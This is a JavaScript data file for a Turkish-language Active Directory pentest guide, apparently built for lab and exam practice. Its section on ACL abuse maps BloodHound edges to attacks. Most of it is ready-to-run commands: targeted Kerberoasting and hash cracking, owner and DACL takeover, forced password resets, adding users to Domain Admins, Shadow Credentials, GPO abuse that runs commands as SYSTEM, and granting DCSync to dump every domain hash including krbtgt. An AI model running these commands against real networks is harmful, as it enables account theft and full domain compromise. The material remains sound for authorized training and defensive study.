/* Section 6 — ACL / Object Abuse (BloodHound edge'leri) */
window.GW.push({
  id: "acl",
  num: 6,
  navTitle: "ACL / Object Abuse",
  title: "ACL / Object Abuse (BloodHound Edge'leri)",
  stage: "privesc",
  intro:
    "<p>BloodHound sana bir <b>saldırı yolu</b> çizer: senin owned node'undan Domain Admins'e giden " +
    "oklar (edge). Her ok, hedef nesne üzerinde bir <strong>ACL/ACE hakkı</strong> demektir — bu bölüm " +
    "o okları <b>gerçek komuta</b> çevirir. Refleks: BloodHound'da elindeki kullanıcıyı <code>Mark as Owned</code> " +
    "yap, sonra <code>Shortest Path to Domain Admins from Owned Principals</code> çalıştır. Çıkan her edge'i " +
    "aşağıdaki tabloda bul, ilgili tekniğe geç.</p>" +
    "<p><b>Altın kural:</b> <code>GenericWrite</code> gördüğün her yerde <u>önce Shadow Credentials</u> dene " +
    "(parolayı değiştirmez, prod'u bozmaz). Parola sıfırlama son çare.</p>",
  callouts: [
    { kind: "tip", text: "**Shadow Creds > parola sıfırlama.** GenericAll/GenericWrite'ın olduğu her yerde önce Shadow Credentials (`certipy shadow auto`) dene — parolayı değiştirmeden NT hash + PKINIT verir, prod'u bozmaz. `ForceChangePassword`'ü ancak DC'de PKINIT/ADCS yoksa kullan. Sertifika yolu için [[adcs]]." },
    { kind: "warn", text: "**Her ACL değişikliğini geri al.** İş bitince `remove groupMember` / `certipy shadow clear` / owner'ı eski haline getir. `dacledit -action backup` ile ACE'yi yedekle ve raporda değişikliği not et. ACE'ler replike olması için birkaç saniye ister — komut hemen çalışmazsa 5-10 sn bekle ve **doğru DC'ye** vur (`-dc-ip $DC_IP`)." },
    { kind: "tip", text: "**Yeni haklar ticket'ta.** Gruba kendini ekledikten sonra eski TGT eski üyeliklerle gelir → `kdestroy` ile temizle ve **yeni bir TGT al**. Aynı şekilde parola değiştirdiysen yeni cred ile yeniden auth ol." }
  ],
  tables: [
    {
      title: "BloodHound Edge → Teknik Haritası",
      headers: ["Edge", "Anlamı", "İstismar / Araç", "Teknik ↓"],
      rows: [
        ["**GenericAll / GenericWrite**", "Nesne üzerinde tam / yazma kontrolü", "targeted Kerberoast · Shadow Creds · reset", "**Tam Kontrol**"],
        ["**WriteDacl / WriteOwner / Owns**", "ACL veya sahip (owner) değiştirme hakkı", "`owneredit.py` + `dacledit.py`", "**Owner/DACL Ele Geçir**"],
        ["**ForceChangePassword**", "Eski parolayı bilmeden parola sıfırla", "`net rpc password` · `bloodyAD`", "**Parola Sıfırla**"],
        ["**AddMember / AddSelf**", "Gruba üye ekleme (haklarını miras al)", "`net rpc group addmem` · `bloodyAD`", "**Gruba Kendini Ekle**"],
        ["**AddKeyCredentialLink**", "msDS-KeyCredentialLink yaz → PKINIT", "`certipy shadow` · `pywhisker`", "**Shadow Creds** → [[adcs]]"],
        ["**GenericAll/WriteDacl on GPO**", "GPO içeriği/ACL'i değiştir → RCE", "`SharpGPOAbuse` · `pygpoabuse`", "**GPO Abuse**"],
        ["**WriteDacl on Domain (DC=..)**", "Domain nesnesine DCSync hakkı ekle", "`bloodyAD add dcsync` · `dacledit`", "**DCSync Ver** → [[dumping]]"]
      ]
    }
  ],
  techniques: [
    {
      id: "genericall-write",
      title: "GenericAll / GenericWrite — Tam Kontrol",
      term: "GenericAll / GenericWrite abuse",
      when: "BloodHound'da owned node'undan hedefe **GenericAll** ya da **GenericWrite** edge'i görünce. Hedef bir user ise en temiz yol targeted Kerberoast (parola değiştirmeden offline crack'lenebilir hash al).",
      prereq: "Hedef user üzerinde GenericAll/GenericWrite. Geçerli domain cred ($USER/$PASS ya da $HASH). SPN yazma hakkı GenericWrite ile gelir.",
      commands: [
        { label: "targetedKerberoast", code: "# GenericWrite/GenericAll on a user → fake SPN ekle, roast et, otomatik temizle\ntargetedKerberoast.py -v -d $DOMAIN -u $USER -p $PASS --request-user $TARGET\n# krb5tgs hash'i offline kır (Kerberoast = mod 13100)\nhashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt" },
        { label: "bloodyAD", code: "# manuel: fake SPN yaz → GetUserSPNs ile roast → SPN'i temizle\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS set object $TARGET servicePrincipalName -v 'fake/svc'\nGetUserSPNs.py -request-user $TARGET -dc-ip $DC_IP '$DOMAIN/$USER:$PASS'\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS remove object $TARGET servicePrincipalName -v 'fake/svc'" },
        { label: "PowerView", code: "# Windows: SPN ekle → ticket al → SPN'i sil\nSet-DomainObject -Identity $TARGET -Set @{serviceprincipalname='fake/SVC'}\nGet-DomainSPNTicket -SPN 'fake/SVC' | Select-Object -Expand Hash\nSet-DomainObject -Identity $TARGET -Clear serviceprincipalname" }
      ],
      output: "`$krb5tgs$23$*...` hash → hashcat -m 13100. Zayıf parola crack olursa hedefin açık parolası eline geçer. targetedKerberoast SPN'i kendisi temizler.",
      next: "Hash crack olmazsa **parola değiştirmeden** Shadow Credentials (bu bölümde ↓) dene; son çare ForceChangePassword. Hedef bir **computer** ise [[delegation]] (RBCD). Crack olursa yeni cred ile [[kerberos]] / [[dumping]].",
      stuck: "Hesabın zaten gerçek bir SPN'i varsa dokunma (üretim SPN'ini bozma). `KDC_ERR_S_PRINCIPAL_UNKNOWN` → SPN henüz replike olmadı, birkaç sn bekle. Hash bir türlü kırılmıyorsa parola güçlü → Shadow Creds'e geç.",
      boxes: ["Support", "Tombwatcher", "Vintage", "Fluffy"],
      deeper: "The Hacker Recipes → ACL abuse · shutdownrepo/bloodyAD"
    },
    {
      id: "writedacl-owner",
      title: "WriteDacl / WriteOwner / Owns — Owner ol, kendine GenericAll ver",
      term: "owneredit + dacledit",
      when: "Edge **WriteOwner**, **WriteDacl** ya da **Owns**. Doğrudan istismar yok; önce nesnenin sahibi olur, sonra kendine FullControl (GenericAll) ACE'si eklersin → ardından bu bölümdeki diğer teknikler açılır.",
      prereq: "Hedef nesne üzerinde WriteOwner / WriteDacl / Owns. Hedefin distinguishedName'i (BloodHound node info → Object ID / DN).",
      commands: [
        { label: "impacket", code: "# 1) hedefin sahibi ol (WriteOwner/Owns gerekir)\nowneredit.py -action write -owner $USER -target-dn 'CN=Target,CN=Users,DC=corp,DC=local' '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP\n# 2) kendine FullControl (GenericAll) ACE ekle (owner => WriteDacl implicit)\ndacledit.py -action write -rights FullControl -principal $USER -target-dn 'CN=Target,CN=Users,DC=corp,DC=local' '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP" },
        { label: "bloodyAD", code: "# tek satırlarla owner + genericAll ver\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS set owner $TARGET $USER\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS add genericAll $TARGET $USER" },
        { label: "PowerView", code: "# Windows: owner değiştir → FullControl ACE ekle\nSet-DomainObjectOwner -Identity $TARGET -OwnerIdentity $USER\nAdd-DomainObjectAcl -TargetIdentity $TARGET -PrincipalIdentity $USER -Rights All" }
      ],
      output: "`owneredit`: 'Owner modified successfully!' · `dacledit`: 'DACL modified successfully!'. Artık hedef üzerinde GenericAll var.",
      next: "GenericAll kazandın → **ForceChangePassword** ya da **Shadow Credentials** ile hedefi ele geçir (bu bölümde ↓). Hedef bir grup ise **Gruba Kendini Ekle**; hedef domain nesnesi ise **DCSync Ver**.",
      stuck: "Değişiklikten önce `dacledit -action backup -target-dn <dn> ...` ile ACL'i yedekle (raporda geri almak için). `principal not found` → DN yanlış, `ldapsearch`/BloodHound'dan tam DN'i teyit et. Owner olmak WRITE_DAC'ı implicit kazandırır — WriteDacl edge'i ayrıca olmasa da owner olduktan sonra dacledit çalışır.",
      boxes: ["Certified", "Tombwatcher", "Forest", "Manager"],
      deeper: "The Hacker Recipes → WriteDACL / WriteOwner · impacket dacledit/owneredit"
    },
    {
      id: "forcechangepassword",
      title: "ForceChangePassword — Parolayı eski parola olmadan sıfırla",
      term: "ForceChangePassword",
      when: "Edge **ForceChangePassword** hedef user'a. Hedefin mevcut parolasını BİLMEDEN yeni parola set edebilirsin — hesabı doğrudan ele geçirirsin.",
      prereq: "Hedef user üzerinde ForceChangePassword (User-Force-Change-Password extended right). Geçerli cred. DC'ye 445/135 (net rpc) veya LDAP erişimi.",
      commands: [
        { label: "Linux", code: "# Samba net — en güvenilir ForceChangePassword yolu\nnet rpc password '$TARGET' 'NewPass123!' -U '$DOMAIN'/'$USER'%'$PASS' -S $DC_IP" },
        { label: "bloodyAD", code: "# LDAP üzerinden parola set\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS set password $TARGET 'NewPass123!'" },
        { label: "rpcclient", code: "# rpcclient setuserinfo2 (level 23)\nrpcclient -U '$DOMAIN/$USER%$PASS' $DC_IP -c 'setuserinfo2 $TARGET 23 NewPass123!'" },
        { label: "PowerView", code: "# Windows\n$np = ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force\nSet-DomainUserPassword -Identity $TARGET -AccountPassword $np" }
      ],
      output: "Hatasız çıktı = parola değişti. Doğrula: `nxc smb $DC_IP -u $TARGET -p 'NewPass123!'` → `[+] $DOMAIN\\$TARGET:NewPass123!`.",
      next: "Yeni cred ile [[enum]] (yeni BloodHound edge'leri), [[kerberos]] roast, ya da bu bölümdeki bir sonraki edge. Hedef ayrıcalıklıysa doğrudan [[dumping]] / [[domainpriv]].",
      stuck: "**DİKKAT: üretim parolasını bozarsın** — sınavda not al, mümkünse Shadow Creds tercih et. `NT_STATUS_ACCESS_DENIED` → edge yok ya da parola politikası (min password age) engelliyor; parola karmaşıklığını karşıla. Clock skew varsa Kerberos yerine `-U` ile NTLM kullan (net rpc zaten NTLM).",
      boxes: ["Blackfield", "Cascade", "Support", "Sauna"],
      deeper: "HackTricks → Force change password · The Hacker Recipes → ForceChangePassword"
    },
    {
      id: "add-member",
      title: "AddMember / Self-Add-to-Group — Gruba kendini ekle",
      term: "AddMember / AddSelf",
      when: "Edge **AddMember**, **AddSelf** ya da bir gruba **GenericWrite/GenericAll**. Kendini (ya da kontrol ettiğin user'ı) gruba ekleyip grubun tüm haklarını miras alırsın — özellikle Domain Admins, Backup Operators, DnsAdmins, Remote Management Users.",
      prereq: "Grup üzerinde AddMember/AddSelf/GenericWrite/GenericAll. Grubun adı veya DN'i.",
      commands: [
        { label: "Linux", code: "# kullanıcıyı gruba ekle\nnet rpc group addmem 'Domain Admins' '$USER' -U '$DOMAIN'/'$USER'%'$PASS' -S $DC_IP\n# üyeliği doğrula\nnet rpc group members 'Domain Admins' -U '$DOMAIN'/'$USER'%'$PASS' -S $DC_IP" },
        { label: "bloodyAD", code: "# ekle → iş bitince kaldır (temizlik!)\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS add groupMember 'Domain Admins' $USER\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS remove groupMember 'Domain Admins' $USER" },
        { label: "PowerView", code: "# Windows\nAdd-DomainGroupMember -Identity 'Domain Admins' -Members $USER\nGet-DomainGroupMember -Identity 'Domain Admins'" }
      ],
      output: "Üyelik eklendi (net rpc hatasız döner). `net rpc group members` / BloodHound'da $USER artık grupta görünür.",
      next: "Grup ayrıcalıklıysa: Domain Admins → [[dumping]] (DCSync/secretsdump); Backup Operators → [[domainpriv]] (SeBackupPrivilege ile NTDS.dit); Remote Management Users → [[dumping]] (evil-winrm). Değilse yeni edge için [[enum]].",
      stuck: "Yeni üyelik mevcut token/ticket'a yansımaz → `kdestroy` yap ve **yeni TGT al**, yoksa eski gruplarla gelirsin. Domain Admins gibi korumalı gruplarda AdminSDHolder bazı değişiklikleri ~60 dk'da geri alabilir. Nested grup zincirini BloodHound'da doğrula.",
      boxes: ["Cascade", "Vintage", "Forest", "Intelligence"],
      deeper: "The Hacker Recipes → Group member · SpecterOps BloodHound edges"
    },
    {
      id: "shadow-credentials",
      title: "AddKeyCredentialLink → Shadow Credentials",
      term: "Shadow Credentials (msDS-KeyCredentialLink)",
      when: "Edge **AddKeyCredentialLink** (ya da GenericWrite/GenericAll) hedef user/computer'a VE DC PKINIT destekler (domain'de bir ADCS/CA sertifikası var). Parola DEĞİŞTİRMEDEN NT hash + Kerberos TGT alırsın — en temiz istismar.",
      prereq: "Hedefte GenericWrite/GenericAll/AddKeyCredentialLink (msDS-KeyCredentialLink yazma). Domain functional level 2016+ ve DC'de PKINIT'i mümkün kılan bir sertifika (ADCS).",
      commands: [
        { label: "certipy", code: "# tam otomatik: keyCredential ekle → PKINIT → NT hash → temizle\ncertipy shadow auto -u '$USER@$DOMAIN' -p '$PASS' -account '$TARGET' -dc-ip $DC_IP" },
        { label: "bloodyAD", code: "# alternatif tek satır\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS add shadowCredentials $TARGET" },
        { label: "pywhisker", code: "# manuel zincir (certipy yoksa)\n# 1) keyCredential ekle → .pfx üretir (pfx parolasını not al)\npywhisker.py -d $DOMAIN -u $USER -p $PASS --target $TARGET --action add\n# 2) pfx ile PKINIT → TGT (AS-REP key'i yazdırır)\ngettgtpkinit.py -cert-pfx OUTPUT.pfx -pfx-pass PFXPASS '$DOMAIN/$TARGET' target.ccache\n# 3) TGT'den NT hash çıkar\nexport KRB5CCNAME=target.ccache\ngetnthash.py -key <AS-REP-key> '$DOMAIN/$TARGET'" },
        { label: "Rubeus", code: "# Windows: Whisker keyCredential ekler, Rubeus PKINIT yapar\nWhisker.exe add /target:$TARGET\nRubeus.exe asktgt /user:$TARGET /certificate:<b64-cert> /password:\"<pfx-pass>\" /getcredentials /nowrap" }
      ],
      output: "`NT hash for '$TARGET': <32-hex>`. Bu hash'le PtH: `nxc smb $DC_IP -u $TARGET -H <hash>` ya da `evil-winrm -i $DC_IP -u $TARGET -H <hash>`.",
      next: "NT hash ile [[kerberos]] (Pass-the-Hash / OverPass-the-Hash), [[dumping]], hedef DA ise [[domainpriv]]. Sertifika tabanlı devam için [[adcs]] (ESC zincirleri).",
      stuck: "`KDC_ERR_PADATA_TYPE_NOSUPP` → DC'de PKINIT/KDC sertifikası yok (ADCS yok) → Shadow Creds çalışmaz, ForceChangePassword'a düş. Server 2012 domain'inde msDS-KeyCredentialLink yoktur. Clock skew'i düzelt (`ntpdate $DC_IP`). Bitince keyCredential'ı sil: `certipy shadow clear` / `pywhisker --action clear`.",
      boxes: ["Certified", "Tombwatcher", "Vintage", "Fluffy"],
      deeper: "Elad Shamir → Shadow Credentials · certipy (ly4k) / pywhisker (ShutdownRepo)"
    },
    {
      id: "gpo-abuse",
      title: "GPO Abuse — GPO üzerinden RCE / local admin",
      term: "GPO abuse (SharpGPOAbuse / pygpoabuse)",
      when: "Edge **GenericWrite/WriteDacl/WriteOwner** bir **GPO** nesnesine (veya bir OU'ya GpLink hakkı). GPO içine startup script / immediate scheduled task / local admin ekleyip GPO'nun bağlı olduğu TÜM makinelerde kod çalıştırırsın.",
      prereq: "GPO üzerinde yazma hakkı VE GPO'nun etkin bir OU/domain'e linkli olması (etkilenecek en az bir makine olmalı). GPO'nun GUID'i (BloodHound / Get-GPO).",
      commands: [
        { label: "SharpGPOAbuse", code: "# Windows: kontrol ettigin user'i bagli makinelerde local admin yap\nSharpGPOAbuse.exe --AddLocalAdmin --UserAccount $USER --GPOName 'Vulnerable GPO'\n# alternatif: SYSTEM olarak komut calistiran computer immediate task\nSharpGPOAbuse.exe --AddComputerTask --TaskName 'Update' --Author '$DOMAIN\\Administrator' --Command 'cmd.exe' --Arguments '/c net localgroup administrators $USER /add' --GPOName 'Vulnerable GPO'" },
        { label: "pygpoabuse", code: "# Linux: GPO GUID'i BloodHound node info / Get-GPO'dan al\npygpoabuse.py '$DOMAIN/$USER:$PASS' -gpo-id '31B2F340-016D-11D2-945F-00C04FB984F9' -command 'net localgroup administrators $USER /add' -dc-ip $DC_IP" },
        { label: "Windows", code: "# hedef makinede politika yenilenince tetiklenir (~90 dk) ya da zorla:\ngpupdate /force" }
      ],
      output: "`SharpGPOAbuse`: 'The version number of the GPO was increased' · `pygpoabuse`: 'ScheduledTask ... created'. Politika yenilenince $USER local admin olur ya da komut SYSTEM olarak koşar.",
      next: "Bağlı makinede local admin → [[privesc]] (SeBackup/token abuse) ya da [[dumping]] (lokal SAM / LSASS). GPO domain veya Domain Controllers OU'suna linkliyse DC'de kod → [[domainpriv]] / [[dumping]].",
      stuck: "Politika ANINDA uygulanmaz — hedefte `gpupdate /force` çalıştıramıyorsan ~90 dk bekle. GPO hiçbir OU'ya linkli değilse (etkilenen makine yok) işe yaramaz. GPO görünen adı ≠ GUID; `{...}` GUID'ini kullan. İş bitince eklenen task/ACE'yi temizle.",
      boxes: ["TheFrizz", "Intelligence", "Manager"],
      deeper: "FSecureLABS/SharpGPOAbuse · Hackndo/pygpoabuse · The Hacker Recipes → GPO"
    },
    {
      id: "grant-dcsync",
      title: "DCSync Hakkı Verme → Tüm Domain'i Dump",
      term: "Grant DCSync + secretsdump",
      when: "Edge **WriteDacl**, **Owns** ya da **GenericAll** **domain nesnesine** (DC=corp,DC=local). Kendine replication (DCSync) haklarını verip krbtgt dahil TÜM domain hash'lerini çekersin — bu genelde zincirin final adımıdır.",
      prereq: "Domain root nesnesi üzerinde WriteDacl / Owns / GenericAll (klasik: Exchange 'Organization Management', WriteDacl on domain). Geçerli cred.",
      commands: [
        { label: "bloodyAD", code: "# $USER'a DS-Replication-Get-Changes + -All ekle (ikisi birden = DCSync)\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASS add dcsync $USER" },
        { label: "dacledit", code: "# impacket ile DCSync ACE ekle (domain DN'ini hedef al)\ndacledit.py -action write -rights DCSync -principal $USER -target-dn 'DC=corp,DC=local' '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP" },
        { label: "secretsdump", code: "# tum domain (krbtgt, Administrator, tum NT hash'ler)\nsecretsdump.py '$DOMAIN/$USER:$PASS'@$DC_IP -just-dc\n# sadece krbtgt (Golden Ticket icin)\nsecretsdump.py '$DOMAIN/$USER:$PASS'@$DC_IP -just-dc-user krbtgt" },
        { label: "PowerView", code: "# Windows: DCSync ACE ekle → mimikatz ile dcsync\nAdd-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' -PrincipalIdentity $USER -Rights DCSync\nmimikatz # lsadump::dcsync /domain:$DOMAIN /user:$DOMAIN\\krbtgt" }
      ],
      output: "`krbtgt:502:aad3b435...:<nthash>:::` ve `Administrator:500:...:<nthash>:::`. Administrator NT hash → PtH ile DA shell. krbtgt hash → Golden Ticket.",
      next: "Administrator hash ile PtH → [[dumping]] (DA shell). krbtgt hash ile [[kerberos]] (Golden Ticket = tam persist). NTLM hash cracklemek istersen hashcat -m 1000. Ayrıntılı dump: [[dumping]].",
      stuck: "`DRSUAPI ... rights not granted` → ACE henüz replike olmadı, 5-10 sn bekle ve `-dc-ip $DC_IP` ile doğru (yazılabilir) DC'ye vur. **Get-Changes VE Get-Changes-All ikisi de** gerekir — `bloodyAD add dcsync` ikisini de ekler, elle eklerken ikisini de ver. RODC'ye DCSync çalışmaz.",
      boxes: ["Forest", "Sauna", "Blackfield", "Cascade"],
      deeper: "HackTricks → DCSync · The Hacker Recipes → DCSync · impacket secretsdump"
    }
  ],
  tablesAfter: [
    {
      title: "ACL Abuse — tek-satır komut cheat",
      headers: ["Amaç", "bloodyAD (Linux)", "impacket / net (Linux)", "Windows (PowerView)"],
      rows: [
        ["Owner ol", "`set owner $TARGET $USER`", "`owneredit.py -action write -owner $USER -target-dn <dn>`", "`Set-DomainObjectOwner -Identity $TARGET -OwnerIdentity $USER`"],
        ["GenericAll ver", "`add genericAll $TARGET $USER`", "`dacledit.py -action write -rights FullControl -principal $USER`", "`Add-DomainObjectAcl -Rights All`"],
        ["Parola sıfırla", "`set password $TARGET 'Pw123!'`", "`net rpc password '$TARGET' 'Pw123!' -U .. -S $DC_IP`", "`Set-DomainUserPassword -Identity $TARGET`"],
        ["Gruba ekle", "`add groupMember <grp> $USER`", "`net rpc group addmem <grp> $USER -U .. -S $DC_IP`", "`Add-DomainGroupMember -Identity <grp> -Members $USER`"],
        ["Shadow Creds", "`add shadowCredentials $TARGET`", "`certipy shadow auto -account $TARGET -u $USER@$DOMAIN`", "`Whisker.exe add /target:$TARGET`"],
        ["DCSync ver", "`add dcsync $USER`", "`dacledit.py -action write -rights DCSync -principal $USER`", "`Add-DomainObjectAcl -Rights DCSync`"]
      ]
    }
  ]
});
